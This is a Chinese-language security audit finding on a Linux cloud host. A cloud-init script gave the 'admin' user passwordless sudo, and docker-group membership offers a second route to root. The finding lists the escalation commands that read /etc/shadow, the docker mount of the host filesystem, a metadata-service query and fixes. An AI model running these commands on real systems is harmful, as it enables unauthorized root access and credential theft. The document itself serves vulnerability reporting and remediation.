# admin 免密 sudo 权限边界提升至 root（Linux 云主机 / cloud-init 误配）

## 结论
普通用户 `admin`(uid=1000) 通过 `sudo -n` 无口令取得 root，可直接读取 `/etc/shadow`。
结合同机 docker 组（gid 994）形成两条独立等价 root 路径；根因是实例 user-data 初始化脚本写入免密 sudo。

## 前置条件
- 持有目标主机上任意普通账号的可用凭据（口令 / 可复用私钥 / 残留私钥恢复），或已有该账号的 webshell/命令执行；
- 该账号在 sudoers 中且规则为 `(ALL) NOPASSWD: ALL`（或账号属 docker 组）。

## 复现命令与判据

### 1. 读规则（只读）
```
sudo -n -l
```
命中：
```
User admin may run the following commands on <hostname>:
    (ALL) NOPASSWD: ALL
```

### 2. 验证 root 与根凭据可读（只读）
```
sudo -n id
sudo -n head -1 /etc/shadow
```
回显：
```
uid=0(root) gid=0(root) groups=0(root)
root:<REDACTED_SHADOW_HASH>:20636:0:99999:7:::
```

### 3. 以该低权账号身份代执行（已有 root/其他会话时）
```
su -s /bin/bash admin -c 'id; sudo -n id; sudo -n head -1 /etc/shadow'
```
回显先显示普通身份与其组：
```
uid=1000(admin) gid=1000(admin) groups=1000(admin),994(docker)
uid=0(root) gid=0(root) groups=0(root)
root:<REDACTED_SHADOW_HASH>:...
```

### 4. docker 组旁路（与 sudo 独立成立）
```
docker run --rm --entrypoint sh -v /:/host <local-image> -c 'id; head -2 /host/etc/shadow'
```
回显 `uid=0(root)` 并读出宿主 `/etc/shadow`。镜像建议用本机已有的，避免拉取失败造成误判。

### 5. 根因取证（判断是否模板级、能否批量排查）
```
curl -s -o - -w '\n%{http_code}\n' http://100.100.100.200/latest/user-data
grep -n 'NOPASSWD' /etc/sudoers /etc/sudoers.d/* 2>/dev/null
```
user-data 中可见：
```
useradd -s /bin/bash -m admin
echo '<ssh public key>' > /home/admin/.ssh/authorized_keys
echo 'admin ALL=(ALL)  NOPASSWD:ALL' >> /etc/sudoers
```
sudoers 中该行重复多行（示例 121–127），说明初始化脚本被多次执行。

## 失败排查
| 现象 | 原因 / 处理 |
|---|---|
| `sudo: a password is required` | 该行被注释或账号不在 sudo 组；NOPASSWD 不成立 |
| `sudo: no tty present and no askpass program` | 漏了 `-n`，或当前为非交互 shell |
| `permission denied ... docker daemon socket` | 账号不在 docker 组，回退 sudo 路径 |
| `-v /:/host` 拉镜像失败 | 换本机已有镜像，不能据此判死 |

## 影响
任何取得 admin 账号（含磁盘残留私钥）者即等同 root；docker 组提供第二条无口令提权路径；可进而落地 root 级持久入口并访问宿主/VPC 内网。

## 修复建议
1. 删除 `/etc/sudoers` 中 `admin ALL=(ALL) NOPASSWD:ALL` 重复条目，改最小权限 + 口令认证；
2. 清理 user-data 中写 sudoers 的逻辑，改用 `/etc/sudoers.d/` 精确配置；
3. 轮换 admin 密钥/口令，收紧 docker 组成员（docker 组≈root，需单独评估）；
4. 对同镜像/同初始化模板实例批量排查相同免密配置。
